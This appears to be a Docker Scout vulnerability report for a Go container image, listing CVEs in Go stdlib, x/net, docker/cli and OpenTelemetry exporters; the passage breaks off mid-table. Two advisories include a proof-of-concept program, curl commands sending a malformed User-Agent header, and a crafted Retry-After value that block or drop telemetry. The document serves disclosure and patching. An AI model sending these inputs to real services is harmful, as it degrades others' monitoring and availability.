---
hide_table_of_contents: true
---

<table>
<tr><td>digest</td><td><code>sha256:3bb8e48a82f1454bdf9bc56a6994dcba2db22be8f4b2f7ab61a5ea59a7e0ac50</code></td><tr><tr><td>vulnerabilities</td><td><img alt="critical: 0" src="https://img.shields.io/badge/critical-0-lightgrey"/> <img alt="high: 6" src="https://img.shields.io/badge/high-6-e25d68"/> <img alt="medium: 9" src="https://img.shields.io/badge/medium-9-fbb552"/> <img alt="low: 1" src="https://img.shields.io/badge/low-1-fce1a9"/> <img alt="unspecified: 2" src="https://img.shields.io/badge/unspecified-2-lightgrey"/></td></tr>
<tr><td>platform</td><td>linux/amd64</td></tr>
<tr><td>size</td><td>69 MB</td></tr>
<tr><td>packages</td><td>339</td></tr>
</table>
</details></table>
</details>

<table>
<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 3" src="https://img.shields.io/badge/H-3-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <!-- unspecified: 0 --><strong>stdlib</strong> <code>1.26.10</code> (golang)</summary>

<small><code>pkg:golang/stdlib@1.26.10</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-97048?s=golang&n=stdlib&t=golang&vr=%3C1.26.12"><img alt="high : CVE--2026--97048" src="https://img.shields.io/badge/CVE--2026--97048-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.26.12</code></td></tr>
<tr><td>Fixed version</td><td><code>1.26.12</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.142%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>69th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A maliciously-crafted Content-Type or Content-Disposition header could cause excessive allocations in parsing, by including large numbers of unused RFC 2231 continuation parameters. This affects net/http.Request form parsing, net/http/httputil.ReverseProxy, and mime/multipart.Reader.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97047?s=golang&n=stdlib&t=golang&vr=%3C1.26.12"><img alt="high : CVE--2026--97047" src="https://img.shields.io/badge/CVE--2026--97047-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.26.12</code></td></tr>
<tr><td>Fixed version</td><td><code>1.26.12</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A malicious backend returning a very large number of trailers could cause excessive consumption in ReverseProxy, due to inefficient trailer deduplication in the net/http server. The server now handles deduplication of large numbers of trailers more efficiently.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97044?s=golang&n=stdlib&t=golang&vr=%3C1.26.12"><img alt="high : CVE--2026--97044" src="https://img.shields.io/badge/CVE--2026--97044-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.26.12</code></td></tr>
<tr><td>Fixed version</td><td><code>1.26.12</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Conversion of Unicode hostnames to ASCII did not limit the maximum size of DNS labels, resulting in potential excessive CPU consumption while processing a long, invalid hostname. IDNA processing now checks the length of labels for validity before conversion.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97054?s=golang&n=stdlib&t=golang&vr=%3C1.26.11"><img alt="medium : CVE--2026--97054" src="https://img.shields.io/badge/CVE--2026--97054-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.26.11</code></td></tr>
<tr><td>Fixed version</td><td><code>1.26.11</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.479%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>43rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

For HTTP/1 servers, when MaxBytesReader's limit is exceeded, "Connection: close" header is automatically set without synchronization, which might race with another header being set explicitly in the server handler. As a result, an HTTP/1 server that utilizes MaxBytesReader or MaxBytesHandler can crash due to runtime panic if its handler reads the request body concurrently with writing the response header.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97049?s=golang&n=stdlib&t=golang&vr=%3C1.26.12"><img alt="medium : CVE--2026--97049" src="https://img.shields.io/badge/CVE--2026--97049-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.26.12</code></td></tr>
<tr><td>Fixed version</td><td><code>1.26.12</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.967%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>64th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A Content-Disposition header containing a small field and/or file name in a long header value (filled with spaces or other parameters) pinned the entire header in memory while only counting the field and file name against parsing limits.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97053?s=golang&n=stdlib&t=golang&vr=%3C1.26.12"><img alt="low : CVE--2026--97053" src="https://img.shields.io/badge/CVE--2026--97053-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.26.12</code></td></tr>
<tr><td>Fixed version</td><td><code>1.26.12</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.704%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>55th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Under certain circumstances, an HTTPS proxy could observe the content of HTTPS requests sent by a net/http client. If the client is configured to use an https:// proxy, and the client sends an unencrypted HTTP request to some target host via the proxy, the encrypted connection to the proxy was improperly placed in the client connection pool under the address of the target host. A subsequent encrypted HTTPS request to that target would then be sent directly to the proxy.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 2" src="https://img.shields.io/badge/H-2-e25d68"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>golang.org/x/net</strong> <code>0.62.0</code> (golang)</summary>

<small><code>pkg:golang/golang.org/x/net@0.62.0</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-97047?s=golang&n=net&ns=golang.org%2Fx&t=golang&vr=%3C0.64.0"><img alt="high : CVE--2026--97047" src="https://img.shields.io/badge/CVE--2026--97047-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.64.0</code></td></tr>
<tr><td>Fixed version</td><td><code>0.64.0</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A malicious backend returning a very large number of trailers could cause excessive consumption in ReverseProxy, due to inefficient trailer deduplication in the net/http server. The server now handles deduplication of large numbers of trailers more efficiently.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97044?s=golang&n=net&ns=golang.org%2Fx&t=golang&vr=%3C0.64.0"><img alt="high : CVE--2026--97044" src="https://img.shields.io/badge/CVE--2026--97044-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.64.0</code></td></tr>
<tr><td>Fixed version</td><td><code>0.64.0</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Conversion of Unicode hostnames to ASCII did not limit the maximum size of DNS labels, resulting in potential excessive CPU consumption while processing a long, invalid hostname. IDNA processing now checks the length of labels for validity before conversion.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 1" src="https://img.shields.io/badge/H-1-e25d68"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>github.com/docker/cli</strong> <code>29.9.3+incompatible</code> (golang)</summary>

<small><code>pkg:golang/github.com/docker/cli@29.9.3%2Bincompatible</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2025-15558?s=golang&n=cli&ns=github.com%2Fdocker&t=golang&vr=%3E%3D19.03.0%2Bincompatible"><img alt="high : CVE--2025--15558" src="https://img.shields.io/badge/CVE--2025--15558-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=19.03.0+incompatible</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.541%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>47th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Docker CLI Plugins: Uncontrolled Search Path Element Leads to Local Privilege Escalation on Windows in github.com/docker/cli

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 3" src="https://img.shields.io/badge/M-3-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracegrpc</strong> <code>1.46.0</code> (golang)</summary>

<small><code>pkg:golang/go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracegrpc@1.46.0</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-162188?s=github&n=otlptracegrpc&ns=go.opentelemetry.io%2Fotel%2Fexporters%2Fotlp%2Fotlptrace&t=golang&vr=%3C1.48.0"><img alt="medium 6.9: CVE--2026--162188" src="https://img.shields.io/badge/CVE--2026--162188-lightgrey?label=medium%206.9&labelColor=fbb552"/></a> <i>Improper Handling of Unicode Encoding</i>

<table>
<tr><td>Affected range</td><td><code>&lt;1.48.0</code></td></tr>
<tr><td>Fixed version</td><td><code>1.48.0</code></td></tr>
<tr><td>CVSS Score</td><td><code>6.9</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.935%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>63rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

### Summary

The OpenTelemetry Go OTLP exporters can place a string containing invalid UTF-8 into a protobuf string field. Protobuf marshaling then rejects the entire export request. In a reproduced trace configuration, an unauthenticated HTTP request supplies the malformed string through its `User-Agent` header. When the resulting span shares a batch with spans from other requests, none of the spans in that batch reach the collector. Repeated malformed requests can cause continuing trace loss while the application continues serving requests.

### Affected configuration and attacker capability

The reporter reproduced this with `go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp` v0.72.0, OpenTelemetry Go SDK and OTLP/HTTP trace exporter v1.47.0, and a `BatchSpanProcessor`. The HTTP endpoint accepted requests without authentication. The attacker controls request metadata bytes, such as `User-Agent`; they need no collector credentials, application account, or cooperation from another user. Affected OTLP trace, metric, and log exporter modules and their version ranges are listed in the advisory's affected products. The same invalid-UTF-8 conversion existed in those modules, although an unauthenticated network path was reproduced only for the trace configuration.

### Reachability and root cause

At reviewed revision `opentelemetry-go-contrib` `0c76f6137a2ceea80984d55e3de165924d823f71` (otelhttp v0.72.0), [the handler records request attributes](https://github.com/open-telemetry/opentelemetry-go-contrib/blob/0c76f6137a2ceea80984d55e3de165924d823f71/instrumentation/net/http/otelhttp/handler.go#L98-L101) and [the semantic-convention code copies `User-Agent` into an attribute](https://github.com/open-telemetry/opentelemetry-go-contrib/blob/0c76f6137a2ceea80984d55e3de165924d823f71/instrumentation/net/http/otelhttp/internal/semconv/server.go#L133-L135) [without changing its bytes](https://github.com/open-telemetry/opentelemetry-go-contrib/blob/0c76f6137a2ceea80984d55e3de165924d823f71/instrumentation/net/http/otelhttp/internal/semconv/server.go#L194-L196).

At reviewed revision `opentelemetry-go` `66cfc9520e205b7d450183532772401bc2b6674c` (v1.47.0), [the trace converter writes a string attribute directly to OTLP `AnyValue.StringValue`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/internal/tracetransform/attribute.go#L86-L89), [the OTLP/HTTP exporter calls `proto.Marshal`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/otlptracehttp/client.go#L274-L286), and [the batch processor clears a batch even when export returns an error](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/sdk/trace/batch_span_processor.go#L298-L310). Corresponding raw-string conversions existed in the [metric](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlpmetric/otlpmetricgrpc/internal/transform/attribute.go#L81-L84) and [log](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlplog/otlploggrpc/internal/transform/log.go#L206-L209) converters. The missing protection is valid-UTF-8 handling before protobuf serialization, rather than a collector-side failure.

### Reproduction and existing protections

The following reproducer and observed output were supplied by the reporter; the full program was not independently rerun as part of this advisory edit. It compares a clean batch, a batch containing clean and malformed requests, and a later clean batch.

1. Set up an instrumented Go program:

```go
package main

import (
	"context"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"time"

	"go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp"
	"go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracehttp"
	sdktrace "go.opentelemetry.io/otel/sdk/trace"
)

func main() {
	// Stand-in collector: count received export requests.
	var exports atomic.Int64
	sink := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.Copy(io.Discard, r.Body)
		exports.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer sink.Close()

	ctx := context.Background()
	exp, err := otlptracehttp.New(ctx,
		otlptracehttp.WithEndpoint(strings.TrimPrefix(sink.URL, "http://")),
		otlptracehttp.WithInsecure())
	if err != nil {
		log.Fatal(err)
	}
	tp := sdktrace.NewTracerProvider(sdktrace.WithBatcher(exp,
		sdktrace.WithBatchTimeout(time.Hour))) // Flush manually for repeatability.
	defer tp.Shutdown(ctx)

	mux := http.NewServeMux()
	mux.Handle("/", otelhttp.NewHandler(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintln(w, "ok")
	}), "repro", otelhttp.WithTracerProvider(tp)))

	// Local test helper, outside instrumentation. Not for production use.
	mux.HandleFunc("/flush", func(w http.ResponseWriter, r *http.Request) {
		before := exports.Load()
		err := tp.ForceFlush(r.Context())
		fmt.Fprintf(w, "export requests=%d; error=%v\n", exports.Load()-before, err)
	})

	log.Println("listening on 127.0.0.1:18080")
	log.Fatal(http.ListenAndServe("127.0.0.1:18080", mux))
}
```

2. Build and run

```sh
go mod init otel-utf8-repro
go get go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp@<!-- -->v0.72.0 \
       go.opentelemetry.io/otel/sdk@<!-- -->v1.47.0 \
       go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracehttp@<!-- -->v1.47.0
go run .
```

3. In another terminal

```sh
base=http://127.0.0.1:18080

# Clean batch: exports successfully.
curl -fsS "$base/clean"
curl -fsS "$base/flush"

# One clean request plus one malformed request: neither span exports.
curl -fsS "$base/clean"
curl -fsS -H $'User-Agent: test-\xff' "$base/poison"
curl -fsS "$base/flush"

# Later clean batch: exports successfully again.
curl -fsS "$base/clean"
curl -fsS "$base/flush"
```

Reported results:

```
export requests=1; error=<nil>
export requests=0; error=traces export: failed to marshal request body in protobuf: string field contains invalid UTF-8
export requests=1; error=<nil>
```

The reporter observed one collector request for the first clean batch, zero for the mixed batch with `string field contains invalid UTF-8`, and one for the later clean batch. The reporter also observed the issue with `X-Forwarded-For` and a percent-encoded URL path, and reported that an attribute length limit did not prevent it. Collector authentication cannot prevent this specific failure because marshaling fails before the request is sent. Export errors are reported through the OTel error handler; a later clean batch can succeed.

### Security consequence and limits

The demonstrated impact is loss of telemetry from the poisoned batch, including spans for unrelated requests. Repeated malformed requests may keep causing batch losses. The report does not demonstrate an application request failure, disclosure of information, modification of persisted traces, collector compromise, or a tenant boundary crossing. Whether the lost traces serve a security audit function depends on the application. The historical vulnerable-version ranges in the affected-products metadata are inferred from the conversion behavior; the reporter directly tested only the versions above. The network reachability of the same weakness in the log and metric exporters was not independently reproduced.

### Fix and workaround

[The merged fix at `273e786fe2aae64cda7146a280a780677d53fb46`](https://github.com/open-telemetry/opentelemetry-go/commit/273e786fe2aae64cda7146a280a780677d53fb46) converts invalid-UTF-8 attribute and log-body string values to OTLP bytes values and replaces invalid UTF-8 in fields that must remain strings. [Release PR #9588](https://github.com/open-telemetry/opentelemetry-go/pull/9588) proposes first patched versions 1.48.0 for the stable trace and metric exporters and 0.24.0 for the experimental log exporters. Those releases are not yet published at the time of this draft.

Until patched exporter versions are available, applications can validate or normalize untrusted strings before recording them as telemetry. For the reproduced HTTP path, this must happen before `otelhttp` records request metadata. This is application-specific and may not cover values recorded by other instrumentation.

### CVSS v4.0 Base severity

**6.9 Medium** — `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N`.

The vulnerable system scored is the instrumented application together with its OpenTelemetry SDK and exporter in the reproduced network-facing configuration.

- **AV:N:** The attacker sends an HTTP request over the network.
- **AC:L:** A malformed header value is sufficient; no complex sequence is needed.
- **AT:N:** No additional prerequisite beyond the vulnerable configuration is required. Repetition can reach ordinary export batches.
- **PR:N:** The reproduced endpoint accepts the request without authentication.
- **UI:N:** No action by another human user is needed.
- **VC:N:** The report shows no information disclosure.
- **VI:N:** The demonstrated effect is omission before export, with no modification of existing telemetry records or application data shown.
- **VA:L:** Export of affected batches is interrupted, while the application continues to serve requests and later clean batches export successfully.
- **SC:N:** No subsequent-system information disclosure is shown.
- **SI:N:** No collector data modification or other subsequent-system integrity impact is shown.
- **SA:N:** The collector remains available; the affected batch never reaches it.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-162186?s=github&n=otlptracegrpc&ns=go.opentelemetry.io%2Fotel%2Fexporters%2Fotlp%2Fotlptrace&t=golang&vr=%3E%3D1.0.0-RC1%2C%3C1.48.0"><img alt="medium 6.9: CVE--2026--162186" src="https://img.shields.io/badge/CVE--2026--162186-lightgrey?label=medium%206.9&labelColor=fbb552"/></a> <i>Integer Overflow or Wraparound</i>

<table>
<tr><td>Affected range</td><td><code>>=1.0.0-RC1<br/><1.48.0</code></td></tr>
<tr><td>Fixed version</td><td><code>1.48.0</code></td></tr>
<tr><td>CVSS Score</td><td><code>6.9</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.839%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>60th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

## Summary

A retryable OTLP response can make the exporter retry loop bypass `RetryConfig.MaxElapsedTime`. In current HTTP exporter releases, a parseable `Retry-After` value of at least 9,223,372,037 seconds, or a sufficiently distant HTTP date, becomes `math.MaxInt64` as a `time.Duration`. The loop checks `elapsed + throttle > maxElapsedTime`; that addition overflows, so it starts an effectively 292-year wait instead of rejecting a delay beyond the retry budget.

With OpenTelemetry Go v1.47.0's HTTP exporters, a synchronous trace export without a caller deadline can therefore block `span.End()` after one crafted response. This is a conditional availability issue in the SDK and its host application, not a vulnerability reachable through arbitrary telemetry input.

## Affected component and configuration

The affected released Go module paths below all start with `go.opentelemetry.io/otel/exporters/otlp/`. The first affected version is the first published version in which a collector-controlled retry delay can reach the overflowing retry-budget comparison.

| OTLP exporter module suffix | First affected published version | Latest release checked |
| --- | --- | --- |
| `otlptrace/otlptracegrpc` | `v1.0.0-RC1` | `v1.47.0` |
| `otlptrace/otlptracehttp` | `v1.0.0-RC2` | `v1.47.0` |
| `otlpmetric/otlpmetricgrpc` | `v0.21.0` | `v1.47.0` |
| `otlpmetric/otlpmetrichttp` | `v0.26.0` | `v1.47.0` |
| `otlplog/otlploggrpc` | `v0.5.0` | `v0.23.0` |
| `otlplog/otlploghttp` | `v0.2.0-alpha` | `v0.23.0` |

Three historical published modules carried the same reachable retry code before it moved into the concrete exporters: `otlptrace` from `v1.0.0-RC1` through `v1.2.0`, `otlpmetric` from `v0.21.0` through `v0.25.0`, and `internal/retry` from `v1.3.0` through its final `v1.17.0` release. The `otlptrace` base module first exposes the flaw through gRPC at RC1; its HTTP path begins at RC2. The retired monolithic `go.opentelemetry.io/otel/exporters/otlp` module through `v0.20.1` does not contain this retry-budget code and is not affected by this overflow.

These boundaries follow the [initial gRPC retry code](https://github.com/open-telemetry/opentelemetry-go/commit/f92a6d83610d2cac83b68ec89f7ada3d30553ab0), [trace HTTP retry adoption](https://github.com/open-telemetry/opentelemetry-go/pull/2095), [metric HTTP retry adoption](https://github.com/open-telemetry/opentelemetry-go/pull/2425), and the [HTTP log parser introduction](https://github.com/open-telemetry/opentelemetry-go/pull/5224), checked against the adjacent release tags.

[Protocol issue #809](https://github.com/open-telemetry/opentelemetry-proto/issues/809) considered a general cap on large `Retry-After` values. This report concerns the Go retry-budget overflow, not the absence of a protocol-wide cap.

- **Runtime reproduced by the reporter:** `otlptrace/otlptracehttp` v1.47.0 (release commit `66cfc9520e205b7d450183532772401bc2b6674c`) with default retry and timeout settings, a loopback endpoint configured with `WithEndpoint` and `WithInsecure`, and `sdk/trace.WithSyncer`. The reporter also reproduced the bypass with a two-second `MaxElapsedTime`.
- **Source inspection:** all six current HTTP and gRPC exporters use the shared retry template at `internal/shared/otlp/retry/retry.go.tmpl`. HTTP trace and metric v1.47.0 and HTTP log v0.23.0 have the same generated retry logic. gRPC `RetryInfo.RetryDelay` can reach the same arithmetic; the gRPC paths were not run for this report. Current gRPC exporters have a default ten-second timeout, but `WithTimeout(0)` and a no-deadline caller leave an unbounded wait. In the earliest gRPC releases, `WithTimeout(0)` instead caused immediate cancellation; a very large configured timeout was needed for a long wait.
- **Historical HTTP parsing:** before trace/metric v1.45.0 and log v0.21.0, HTTP `Retry-After` integers were interpreted as nanoseconds; a parseable `9223372036854775807` reaches the overflow. Since those releases, integers are interpreted as seconds and values of at least `9223372037` saturate to the same duration. The trigger size changed; the retry-budget flaw did not.
- **Current development branch:** at `69dad8df23bee2b020c96869dd6e909dc9f8da6c`, the shared comparison is still present. PR #9080 added an overall export deadline for the HTTP client built by the exporter, bounding the default HTTP case to ten seconds. `WithHTTPClient` takes precedence over that timeout, and `WithTimeout(0)` disables it; with either option and no caller deadline, the wait remains unbounded by an export deadline. Default batch-processor and gRPC exports have their own deadlines.

## Attacker capability

The attacker must control a retryable response from the configured OTLP collector or an intermediary, or be able to alter that response on the network path of a plaintext HTTP connection. A single HTTP 429, 502, 503, or 504 response with a suitable `Retry-After` header suffices. For example, `Retry-After: 9223372037` is a parseable input that reaches the saturation branch. No application-side input change or repeated response is needed. A remote party that cannot influence the collector response cannot trigger this path merely by sending telemetry or requests to the application.

## Reachable behavior and missing protection

At the reviewed v1.47.0 commit:

1. [`client.go:261-266`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/otlptracehttp/client.go#L261-L266) wraps retryable responses with their headers.
2. [`client.go:409-422`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/otlptracehttp/client.go#L409-L422) converts an oversized but parseable `Retry-After` integer to `math.MaxInt64`; a far-future HTTP date can produce the same saturated duration.
3. [`retry.go:106-115`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/otlptracehttp/internal/retry/retry.go#L106-L115) selects `delay := max(throttle, bOff)`, then checks `elapsed + throttle > maxElapsedTime`. With a positive elapsed duration and `throttle == math.MaxInt64`, the addition wraps negative and the check fails. The subsequent timer waits for the selected maximum duration or context cancellation. The code is generated from the shared retry template.
4. [`client.go:476-490`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/otlptracehttp/client.go#L476-L490) cancels the v1.47.0 HTTP export context on exporter shutdown but does not install an overall deadline. `http.Client.Timeout` limits an individual HTTP round trip, not the retry wait.
5. [`simple_span_processor.go:67-106`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/sdk/trace/simple_span_processor.go#L67-L106) exports from `OnEnd` with `context.Background()` while holding `exporterMu`. Further `span.End()` calls wait on that mutex, and `TracerProvider.Shutdown(ctx)` cannot reach exporter shutdown while waiting to acquire it.

Under OpenTelemetry's security model, this is a bypass of a documented resource limit in the SDK, rather than ordinary backpressure or a collector outage. It is not an availability attack against an endpoint by an authenticated client. Direct exporter shutdown or cancellation of an export context can release a blocked wait; the `WithSyncer` path supplies no deadline to that export.

## Security consequence and evidence

The immediate impact is loss of availability for work ending spans in an application using the synchronous processor. One affected export can hold the processor mutex after the collector recovers; later `span.End()` calls and provider shutdown can remain blocked. In an application whose workers end spans, subsequent blocked calls can exhaust those workers; this follows from the shared mutex and was not separately load-tested. No confidentiality or integrity impact has been established.

The reporter used a loopback HTTP server with `otlptracehttp` v1.47.0 and `sdktrace.WithSyncer(exp)`. `Retry-After: 3600` and `9223372036` failed promptly with "max retry time would elapse". Values `9223372037`, `99999999999999`, and `9223372036854775807`, as well as a year-9999 HTTP date, left `span.End()` blocked beyond the configured retry budget after one request; a second `span.End()` and `TracerProvider.Shutdown` also blocked. Direct exporter shutdown released the calls. A non-retryable 400 response returned immediately. A batch span processor with a three-second export timeout returned after that timeout.

The reporter observed each blocked case for at most about 13 seconds; the effectively indefinite wait follows from the timer duration and absence of a deadline on the tested path. An independent regression test against retry code identical to v1.47.0 substituted `math.MaxInt64` as the throttle and a recording wait function: the loop entered the wait instead of returning "max retry time would elapse". The HTTP metric/log and gRPC paths remain source-inspected rather than runtime-reproduced here.

The simple span processor is documented as not recommended for production use. The default batch-processor export timeouts and the default gRPC exporter timeout bound their corresponding calls; the current development branch's default HTTP timeout also bounds its default configuration. These protections do not enforce `MaxElapsedTime` itself and do not cover HTTP exports using `WithHTTPClient` or `WithTimeout(0)` without a caller deadline.

## Severity assessment

**Proposed CVSS-B: 6.9 (Medium)** — `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N`. This conservative assessment follows the [OpenTelemetry security policy](https://github.com/open-telemetry/.github/blob/main/SECURITY.md) and the [FIRST CVSS v4.0 guidance](https://www.first.org/cvss/v4.0/specification-document). The vulnerable system scored is the SDK together with its host application in the affected synchronous-export configuration.

- **AV:N:** a configured collector can supply the response over a network; an on-path attacker against plaintext HTTP is another possible route.
- **AC:L:** one fixed header value produces the failure deterministically; no mitigation bypass or race is required.
- **AT:N:** the affected configuration is assumed for a Base assessment. The collector-controlled route requires no separate timing or network-injection condition. A nondefault processor choice alone does not justify `AT:P`.
- **PR:N:** the attacker needs no privileges on the application.
- **UI:N:** no human must act during exploitation once the exporter is running.
- **VC:N, VI:N:** no disclosure or modification is demonstrated.
- **VA:L:** one response blocks the synchronous export, later `span.End()` calls on that processor, and provider shutdown after the response is over. This interrupts application work using the processor, but a complete host-service denial or other direct serious consequence has not been demonstrated. A production application whose critical request workers all end spans synchronously could have a more severe outcome; that scenario remains untested.
- **SC:N, SI:N, SA:N:** no separate subsequent system impact is established; the host application is part of the vulnerable system.

This score reflects the confirmed blocked-call impact and the limits of the evidence. The simple span processor is not recommended for production use. Default batch exports and the current development branch's default HTTP exporter have effective deadlines, so their availability impact is narrower.


## Credit

Reported by Chris Purcell (L3Digital LLC; affiliated GitHub organization: @<!-- -->L3DigitalNet), with @<!-- -->Feldspar-AI-Agent as the reporting tool, as requested in the reporter's credit update.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-162195?s=github&n=otlptracegrpc&ns=go.opentelemetry.io%2Fotel%2Fexporters%2Fotlp%2Fotlptrace&t=golang&vr=%3E%3D1.11.2%2C%3C%3D1.47.0"><img alt="medium 5.7: CVE--2026--162195" src="https://img.shields.io/badge/CVE--2026--162195-lightgrey?label=medium%205.7&labelColor=fbb552"/></a> <i>Exposure of Sensitive Information to an Unauthorized Actor</i>

<table>
<tr><td>Affected range</td><td><code>>=1.11.2<br/><=1.47.0</code></td></tr>
<tr><td>Fixed version</td><td><code>1.48.0</code></td></tr>
<tr><td>CVSS Score</td><td><code>5.7</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:L/AC:L/AT:P/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.258%</code></td></tr>
